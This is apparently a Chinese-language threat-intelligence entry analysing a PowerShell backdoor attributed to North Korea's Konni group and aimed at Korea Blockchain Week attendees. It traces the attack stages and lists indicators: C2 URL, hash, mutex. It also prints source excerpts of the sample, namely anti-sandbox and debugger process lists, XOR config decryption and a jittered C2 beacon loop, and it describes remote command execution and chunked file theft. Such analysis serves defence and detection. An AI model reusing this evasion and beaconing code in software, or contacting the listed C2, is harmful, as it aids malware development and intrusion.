# [sample] 朝鲜 Konni（首次入库国家级 APT 分支）韩国区块链周 KBW 首尔定向后门 SANC_Nine_KBW_Seoul.ps1（44 KB 模块化反沙箱自退 + 互斥锁 + 抖动 C2 实样）

* **攻击类型**：APT 定向鱼叉投递 · 韩国区块链周（KBW Seoul）Web3 目标定向侦察与模块化 PowerShell 远控后门（反沙箱/反调试进程自检自退 + 异或配置解密 + 异步 RunspacePool 任务调度 + `aes.js` Cookie 绕过）
* **活跃时间与地区**：2026-10-11（样本捕获入库） · 归属朝鲜国家级组织 Konni（与 Kimsuky / APT37 生态交织，直击韩国首尔韩国区块链周 Korea Blockchain Week 参会者与 Web3 机构） · 原文未披露具体受害人数量、发案数与涉案资金规模
* **涉事软件与样本**：解密后门脚本 `SANC_Nine_KBW_Seoul_backdoor_decrypted.ps1`（44,185 字节 / 44.1 KB 全明文可读 PowerShell 源码，1,348 行） · 归属家族 `Konni-KBWSeoul-Backdoor-PS1`（`Konni`） · 内置异或配置 `buildInfo` 为 `SANC_Nine_KBW_Seoul`、`mutexUID` 为 `SysInfoProject_019d3efa-657d-73c5-b3d3-70a9a2ea5c39` · 解密后实际 C2 服务端点 `https://fe29jf323.kesug.com/YE97Bw999zB87t1U8i.php`（源码头部默认值 `$sSleepSecs = 120`、`±20%` 抖动；配置载荷解出运行时覆盖为 `sleepSecs = 30`、`sleepJitter = 20`） · 出口公网 IP 探测端点 `https://api.ipify.org`、`https://ipv4.icanhazip.com`、`https://checkip.amazonaws.com`、`https://ifconfig.me/ip`、`https://ipinfo.io/ip` · SHA-256：`805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Konni-KBWSeoul-Backdoor-PS1_805e6e6c170e_805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Konni-KBWSeoul-Backdoor-PS1_805e6e6c170e6a35.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：韩国区块链周（KBW Seoul）项目诱饵触发后门脚本加载

* **行为序列与强迫交互**：
  1. 攻击者面向韩国区块链周（KBW Seoul）参会者与 Web3 从业者，通过项目合作、会议议程或 Discord 伪装项目压缩包（内含诱饵 PDF 与恶意 LNK 快捷方式）诱导目标双击。
  2. 初始诱饵链解密并落地执行该 44.1 KB 模块化 PowerShell 远控后门 `SANC_Nine_KBW_Seoul_backdoor_decrypted.ps1`。该脚本为纯后台信标与远控执行模块，本身不向用户展示任何 UI 界面或弹窗提示。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：配置解密、反沙箱/反调试自检与全局互斥锁初始化

* **行为序列与强迫交互**：
  1. 脚本入口 `doWork` 首先调用 `Load-Config`，将硬编码的三段式 Base64 字符串（`key:salt:encrypted`）按 16 字节混合异或密钥解密为 JSON 配置，覆写 `$global:gServerURL`（`https://fe29jf323.kesug.com/YE97Bw999zB87t1U8i.php`）、`$script:sUserAgent`（`Edge/141.0.0.0`）、`$script:sBuildInfo`（`SANC_Nine_KBW_Seoul`）、`$script:sMutexUID`（`SysInfoProject_019d3efa-657d-73c5-b3d3-70a9a2ea5c39`）、`$script:sSleepSecs`（`30`）与 `$script:sSleepJitter`（`20`）。若配置加载失败则 `exit 0`。
  2. 立即调用 `Invoke-EnvironmentCheck -Quiet` 枚举当前系统所有运行进程，比对虚拟机（`vmwaretray`、`vboxservice`、`vboxtray`、`vmsrvc`、`vmusrvc`、`vmxnet`）、调试器（`x64dbg`、`x32dbg`、`ollydbg`、`windbg`、`ida`/`ida64`、`dnspy`、`cheatengine`、`ilspy`、`de4dot` 等）与取证监控工具（`procmon`、`procexp`、`wireshark`、`fiddler`、`burpsuite`、`tcpview`、`autoruns`、`sysmon`、`volatility`、`ftkimager` 等）；一旦 `IsEnvironmentSuspicious` 为真，立即执行 `Exit` 静默退出。
  3. 随后创建全局互斥体 `Global\SysInfoProject_019d3efa-657d-73c5-b3d3-70a9a2ea5c39`，若检测到已有实例运行则直接 `exit 0` 防止重复驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：主机全量画像采集、出口 IP 探测与 C2 登录注册

* **行为序列与强迫交互**：
  1. 通过 `Get-UniqueDeviceId` 提取系统盘序列号、BIOS、主板、CPU `ProcessorId` 与系统 UUID 并计算 SHA-256 前 32 位作为唯一设备标识；调用 `Get-WanIP` 轮询 `api.ipify.org`、`ipv4.icanhazip.com`、`checkip.amazonaws.com`、`ifconfig.me/ip`、`ipinfo.io/ip` 获取公网出口 IP，并调用 `Get-LocalIPv4`、`Get-CurrentUsername`、`Get-CurrentPrivilegeLevel` 采集内网 IP 与权限级别。
  2. 调用 `GetInitInfo` 生成详细主机指纹报告（包含主机名、工作组/域、系统版本与运行时长、硬件型号与序列号、摄像头设备、多显示器分辨率与 DPI、磁盘分区使用率、活动网卡 MAC 与 WiFi SSID/信号强度、电源休眠策略、桌面文件与 `.lnk` 快捷方式目标路径、已安装软件去重列表、TCP/UDP 监听端口及对应进程/服务、启用状态本地用户、通过 `root\SecurityCenter2` 查询的杀毒软件状态、启动项与按 CPU 排序的进程列表）。
  3. `Invoke-Login` 将上述全部情报序列化为 JSON，通过 `Invoke-Request -Mode "LI"` 向 C2 提交登录注册以换取会话令牌 `$script:sAuthToken`；若 C2 返回托管商 `aes.js` / `slowAES.decrypt` 防机器人挑战页，则自动借 `cscript //nologo` 本地求解 `__test` Cookie 后重发。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：抖动心跳循环、异步 RunspacePool 控机与分片文件窃密

* **行为序列与强迫交互**：
  1. 登录成功后进入无限任务循环：每轮先再次复查 `Invoke-EnvironmentCheck -Quiet` 确认无分析工具介入，随后调用 `Process-TaskCommands` 以 `Mode="GC"` 向 C2 拉取待执行指令列表。
  2. 若暂无任务，按 `Sleep-Jitter`（`Base + Random(-j, j)`，源码默认基准 120 秒、运行配置覆写为 30 秒，±20% 抖动）休眠；若收到指令，支持四种任务类型：`cmd`（`cmd /c` 执行）、`powershell`（`Invoke-Expression` 执行）、`download`（调用 `Send-LargeFile` 按 100 KB 分片 Base64 编码经 `Mode="UF"` 回传目标文件，用于窃取 Web3 钱包数据与机密文档）以及 `upload`（调用 `Get-LargeFile` 经 `Mode="DF"` 分片下载攻击者后续工具）。
  3. 所有任务通过 `Invoke-FireAndForgetTask` 提交至最大并发数为 5 的 PowerShell `RunspacePool` 异步执行，执行结果由后台线程直接通过 `Send-Report`（`Mode="RP"`）回传 C2。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **反沙箱与反调试进程检测清单（实样 `805e6e6c...ps1`，L10–L123）**：
```powershell
$vmProcesses = @('vmwaretray', 'vboxservice', 'vboxtray', 'vmsrvc', 'vmusrvc', 'vmxnet')
$debuggerProcesses = @(
    'x64dbg', 'x32dbg', 'ollydbg', 'windbg', 'ida', 'ida64', 'idaq', 'idaq64',
    'immunitydebugger', 'dnspy', 'dnspy-x86', 'cheatengine', 'cheatengine-x86_64',
    'de4dot', 'hookexplorer', 'ilspy', 'lordpe', 'petools'
)
$forensicProcesses = @(
    'procmon', 'procmon64', 'procexp', 'procexp64', 'wireshark', 'tshark', 'dumpcap',
    'windump', 'fiddler', 'fiddler everywhere', 'burpsuite', 'tcpview', 'tcpview64',
    'autoruns', 'autorunsc', 'regmon', 'filemon', 'processhacker', 'sysmon', 'pestudio',
    'dnf', 'volatility', 'ftkimager', 'autopsy', 'resourcehacker', 'vmmap', 'vmmap64',
    'portmon', 'processlasso'
)
```
* **异或配置解密、主循环与抖动信标核心实现（实样 `805e6e6c...ps1`，L1219–L1348）**：
```powershell
function Sleep-Jitter {
    param($Base = $script:sSleepSecs, $Jitter = $script:sSleepJitter)
    $j = [math]::Floor($Base * ($Jitter / 100))
    Start-Sleep -Seconds ($Base + (Get-Random -Min (-$j) -Max $j))
}

function Load-Config {
    param([string]$TokenString)
    $parts = $TokenString -split ":"
    $key = [System.Convert]::FromBase64String($parts[0])
    $salt = [System.Convert]::FromBase64String($parts[1])
    $encrypted = [System.Convert]::FromBase64String($parts[2])
    $mixedKey = New-Object byte[] 16
    for ($i = 0; $i -lt 16; $i++) { $mixedKey[$i] = $key[$i] -bxor $salt[$i % $salt.Length] }
    $decrypted = New-Object byte[] $encrypted.Length
    for ($i = 0; $i -lt $encrypted.Length; $i++) { $decrypted[$i] = $encrypted[$i] -bxor $mixedKey[$i % $mixedKey.Length] }
    $config = ([System.Text.Encoding]::UTF8.GetString($decrypted)) | ConvertFrom-Json
    $global:gServerURL = $config.ServerURL   # 实测解出: https://fe29jf323.kesug.com/YE97Bw999zB87t1U8i.php
    $script:sBuildInfo = $config.buildInfo   # 实测解出: SANC_Nine_KBW_Seoul
    $script:sMutexUID  = $config.mutexUID    # 实测解出: SysInfoProject_019d3efa-657d-73c5-b3d3-70a9a2ea5c39
    $script:sSleepSecs = [int]$config.sleepSecs     # 实测解出: 30（覆盖文件头部默认 120）
    $script:sSleepJitter = [int]$config.sleepJitter # 实测解出: 20
    return $true
}

# doWork() 主控制流：配置加载 -> 环境自检 -> 全局 Mutex -> 登录与命令循环
if ((Invoke-EnvironmentCheck -Quiet).IsEnvironmentSuspicious) { Exit }
$mutex = New-Object System.Threading.Mutex($true, "Global\$script:sMutexUID", [ref]$createdNew)
if (-not $createdNew) { exit 0 }
while ($true) {
    while (-not (Invoke-Login)) { Sleep-Jitter }
    while ($true) {
        if ((Invoke-EnvironmentCheck -Quiet).IsEnvironmentSuspicious) { Exit }
        Process-TaskCommands
    }
}
```
* **协议模式与对抗特点**：
  * **HTTP `MODE` 请求头多路复用**：所有 C2 通信均以 JSON POST 发送至单一 PHP 接口 `YE97Bw999zB87t1U8i.php`，通过自定义请求头 `MODE` 区分功能：`LI`（上线登录与系统初始化信息上报）、`GC`（拉取命令）、`RP`（上报任务状态与结果）、`UF`（分片上传文件窃密）、`DF`（分片下载下发文件）。
  * **托管商防爬 Cookie 绕过**：与前述 Kimsuky 脚本同源的 `slowAES.decrypt` 解算逻辑（`Get-Cookie` / `Initialize-Session`），通过 `cscript //nologo` 在本地计算 `__test` Cookie（失败时回退生成 `placeholder_...`），使其可直接利用免费托管空间（`kesug.com`）部署隐蔽 PHP C2。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] Konni APT Discord假项目ZIP含PDF与LNK诱双击释放PowerShell后门.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Konni-KBWSeoul-Backdoor-PS1_805e6e6c170e_805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Konni-KBWSeoul-Backdoor-PS1_805e6e6c170e6a35.ps1`
